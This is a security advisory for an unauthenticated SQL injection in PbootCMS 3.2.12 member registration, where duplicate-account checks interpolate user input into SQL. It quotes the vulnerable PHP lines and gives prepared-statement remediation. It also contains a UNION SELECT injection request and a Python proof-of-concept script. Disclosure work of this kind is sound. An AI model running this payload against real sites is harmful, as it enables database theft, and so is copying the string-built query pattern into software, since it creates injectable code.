# VULN-02: PbootCMS 3.2.12 Member Registration SQL Injection

## Title

PbootCMS 3.2.12 Member Registration SQL Injection in Duplicate-Account Checks

## Product

PbootCMS

## Affected Version

3.2.12

## Vulnerability Type

- CWE-89: SQL Injection

## Severity

- Critical
- CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L
- Base Score: 9.8

## Overview

The frontend member registration flow performs duplicate-account checks by embedding attacker-controlled username, email, or mobile values into SQL conditions without parameterized queries. This creates an unauthenticated SQL injection risk during registration requests.

## Audit Methodology

The issue was identified through static code review of the registration flow and supporting query layer.

## Audit Workflow

1. Reviewed `apps/home/controller/MemberController.php`.
2. Located duplicate-account checks for email, mobile, and username registration paths.
3. Traced each check into `checkUsername()` in the model layer.
4. Followed the query path into `core/basic/Model.php`.
5. Confirmed direct construction of SQL conditions from user input.

## Affected Code Locations

File: `apps/home/controller/MemberController.php`

```php
if ($this->model->checkUsername("useremail='$useremail' OR username='$useremail'")) {

if ($this->model->checkUsername("usermobile='$usermobile' OR username='$usermobile'")) {

if ($this->model->checkUsername("username='$username' OR useremail='$username' OR usermobile='$username'")) {
```

## Root Cause

Registration uniqueness checks are implemented with raw string-based SQL conditions built from attacker-controlled input. No parameter binding is used.

## Reproduction Steps

```http
POST /member/register HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=test' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19 -- &password=123456&rpassword=123456
```

Observe anomalous responses, SQL errors, or evidence of manipulated query behavior.

## Embedded PoC Script

```python
import requests

url = "http://localhost:8888/index.php?member/register"
data = {
    "username": "test' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19 -- ",
    "password": "123456",
    "rpassword": "123456",
    "checkcode": "",
}
r = requests.post(url, data=data, timeout=10)
print(r.status_code)
print(r.text[:500])
```

## Impact

- Unauthorized data extraction from the database
- Potential disclosure of administrative password hashes
- Possible follow-on compromise depending on the backend database behavior

## Remediation

- Replace duplicate-account SQL checks with prepared statements
- Centralize uniqueness validation into a safe data access layer
